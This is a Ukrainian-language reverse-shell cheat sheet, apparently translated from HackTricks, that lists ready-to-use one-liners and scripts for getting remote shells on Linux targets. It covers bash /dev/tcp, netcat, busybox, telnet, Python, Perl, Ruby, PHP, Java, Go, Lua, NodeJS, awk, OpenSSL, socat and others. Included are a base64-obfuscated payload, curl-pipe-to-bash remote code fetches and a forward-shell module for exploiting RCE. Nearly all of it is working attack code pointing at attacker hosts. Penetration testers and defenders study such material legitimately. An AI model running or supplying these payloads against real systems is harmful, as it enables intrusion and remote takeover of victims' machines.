# <span class="translation-source-anchor" id="shells---linux"></span>Оболонки — Linux

{{#include ../../banners/hacktricks-training.md}}

Якщо у вас є запитання щодо будь-якої з цих оболонок, перевірити їх можна за допомогою [explainshell](https://explainshell.com/).<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>Повноцінний TTY

**Щойно ви отримаєте зворотну оболонку**[ **прочитайте цю сторінку, щоб отримати повноцінний TTY**](full-ttys.md).

Наведені нижче базові корисні навантаження для зворотної оболонки також описані в шпаргалках HighOn.Coffee та PayloadsAllTheThings; перш ніж вибирати варіант, перевірте наявність потрібного інтерпретатора й утиліт на цільовій системі.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

Не забудьте перевірити й інші оболонки: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh і bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Оболонка із безпечними символами

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Пояснення щодо оболонки

Нижче наведено короткий опис документованої поведінки Bash в інтерактивному режимі та під час перенаправлення:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: Ця частина команди запускає інтерактивну оболонку Bash (`-i`).
2. **`>&`**: Ця частина команди — скорочений запис для **перенаправлення стандартного виводу** (`stdout`) і **стандартної помилки** (`stderr`) до **того самого призначення**.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: Це спеціальний файл, який **представляє TCP-з’єднання із вказаною IP-адресою та портом**.
   - **Перенаправляючи потоки виводу й помилок до цього файлу**, команда фактично надсилає вивід інтерактивного сеансу оболонки на машину зловмисника.
4. **`0>&1`**: Ця частина команди **перенаправляє стандартне введення (`stdin`) до того самого призначення, що й стандартний вивід (`stdout`)**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>Створити у файлі й виконати

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>Оболонка прямого з’єднання

Якщо доступне RCE, але зворотну оболонку блокує брандмауер, NAT або фільтрація вихідного трафіку, оболонка прямого з’єднання через канал RCE може забезпечити напівінтерактивний сеанс.<sup>[[12]](#references)</sup>

Для цього рекомендується інструмент [toboggan](https://github.com/n3rada/toboggan.git), який обгортає механізм виконання команд в інтерактивний сеанс.<sup>[[12]](#references)</sup>

Щоб скористатися toboggan, створіть модуль Python, налаштований під контекст RCE цільової системи; інтерфейс модуля очікує функцію `execute(command, timeout)`, яка повертає вивід команди.<sup>[[12]](#references)</sup> Наприклад, модуль `nix.py` можна побудувати так:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Запустіть модуль за допомогою поточного формату командного рядка toboggan:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Це запускає інтерактивний сеанс. Для вбудованого бекенда Burp Suite використовуйте `toboggan --request burp_request.xml`; для бекенда-обгортки команд використовуйте `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Інший варіант — реалізація оболонки прямого з’єднання від `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Потрібно змінити такі частини:<sup>[[13]](#references)</sup>

- URL вразливого хоста
- Префікс і суфікс вашого корисного навантаження (якщо є)
- Спосіб надсилання корисного навантаження (заголовки? дані? додаткова інформація?)

Після цього можна **надсилати команди** або скористатися **командою `upgrade`** , щоб отримати повноцінний PTY; реалізація опитує вивід приблизно кожні 1,3 секунди.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox поєднує багато утиліт в одному невеликому виконуваному файлі й часто використовується в малих або вбудованих системах Linux. Якщо окремої програми `nc` немає, перевірте, чи доступна вона через BusyBox:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

Якщо `busybox nc` доступна, але інтерактивне виконання працює нестабільно, адаптуйте шаблон із FIFO з розділу про `nc` для цього аплета:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Перегляньте офіційні інструкції з розгортання на [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Зловмисник**

```bash
while true; do nc -l <port>; done
```

Використайте ту саму послідовність введення Enter/CTRL+D, що описана в розділі Whois.<sup>[[3]](#references)</sup>

**Жертва**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Через явний вихідний проксі-сервер

Якщо ціль може підключитися до HTTP-проксі з підтримкою `CONNECT` або до SOCKS-проксі, але не може встановити пряме TCP-з’єднання з прослуховувачем, використайте **Ncat** у режимі підключення. Проксі має дозволяти тунель до хоста й порту слухача; `CONNECT` пересилає байти лише після встановлення з’єднання, тож звичайна оболонка — це **не** HTTP-трафік і вона не стає зашифрованою лише через використання HTTP-проксі.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

Для проксі з автентифікацією Ncat приймає `--proxy-auth` або `NCAT_PROXY_AUTH` (останній варіант дає змогу не передавати облікові дані в аргументах команди).<sup>[[23]](#references)</sup> За замовчуванням проксі самостійно розв’язує імена цільових хостів; використовуйте `--proxy-dns local` лише тоді, коли потрібне локальне розв’язання імен.<sup>[[23]](#references)</sup> Якщо проксі вимагає TLS або протоколи прикладного рівня, окрім `CONNECT`, використовуйте відповідний зашифрований транспорт, а не вважайте, що порт 443 маскує звичайну оболонку; див. [тунелювання та переадресацію портів](../tunneling-and-port-forwarding.md), щоб дізнатися про транспорт на основі WebSocket.<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (вбудований TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – сучасний слухач, схожий на netcat, написаний мовою Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Серед функцій, задокументованих проєктом:<sup>[[5]](#references)</sup>
- Історія команд і автодоповнення в інтерактивному режимі
- `-s` — вибір виконуваного файла оболонки, який використовує `connect`

## pwncat-cs

Якщо у вас уже є **будь-яка необроблена зворотна оболонка** , але потрібен слухач, який налаштує зручніший сеанс, `pwncat-cs` може обробити з’єднання та спробувати створити віддалений PTY.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Також підтримуються **зашифровані** канали `ssl-bind` і `ssl-connect`, тож їх можна поєднати з корисним навантаженням `ncat --ssl` або `socat OPENSSL:`, коли потрібне шифрування транспорту.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (з шифруванням і підтримкою переходу між мережами)

`revsh` — це невеликий клієнт-сервер на C, який забезпечує повноцінний TTY через **зашифрований тунель Діффі—Геллмана** і за бажанням може під’єднати інтерфейс **TUN/TAP** для переходу між мережами, подібного до VPN.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Серед корисних параметрів, задокументованих для `revsh`:<sup>[[6]](#references)</sup>
- `-b`: режим оболонки з прив’язуванням порту (увімкніть його на обох кінцях)
- `-D [LHOST:]LPORT` або `-B [RHOST:]RPORT`: динамічна переадресація SOCKS 4/4a/5
- `-x`: вимкнути автоматичне налаштування проксі, зокрема налаштування TUN/TAP за замовчуванням

Зашифрований тунель не дає передавати трафік оболонки у відкритому вигляді, але сам по собі не обходить мережеві політики.<sup>[[6]](#references)</sup>

## OpenSSL

У цьому розділі використовуються команди OpenSSL `req`, `s_server` і `s_client`, щоб створити сертифікат і передати оболонку через TLS.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

Зловмисник (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

Жертва

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Якщо вам потрібні окремі канали введення та виведення, можна й надалі використовувати класичну схему з **двома слухачами** .<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>Оболонка з прослуховуванням порту

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Зворотна оболонка

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**Зловмисник**

```bash
while true; do nc -l 79; done
```

Щоб надіслати команду, введіть її, натисніть Enter, а потім CTRL+D (щоб припинити введення зі STDIN).<sup>[[3]](#references)</sup>

**Жертва**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Буде виконано спробу підключення до вашої системи через порт 6001.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Щоб перехопити зворотну оболонку, запустіть X-сервер, що прослуховує порт 6001, як показано нижче.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

від [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). ПРИМІТКА: Java-зворотна оболонка також працює з Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Пам’ятка зі зворотних оболонок: PHP, ASP, Netcat, Bash і Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Пам’ятка зі зворотних оболонок](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Використання Whois і Finger для зворотних оболонок](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings — шпаргалка зі зворотних оболонок](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat — сучасний слухач портів і зворотна оболонка](https://github.com/robiot/rustcat)
- [6] [revsh — зворотна оболонка з підтримкою термінала, тунелюванням даних і розширеними можливостями pivoting](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) — платформа для постексплуатації](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Довідник Bash: перенаправлення](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Довідник Bash: запуск Bash](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Інструкції з розгортання Global Socket](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Реверсивна оболонка на чистому Groovy/Java](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Проксіювання Ncat](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Виконання команд у Ncat](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Довідник Ncat](https://nmap.org/book/ncat-man.html)
- [24] [README wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
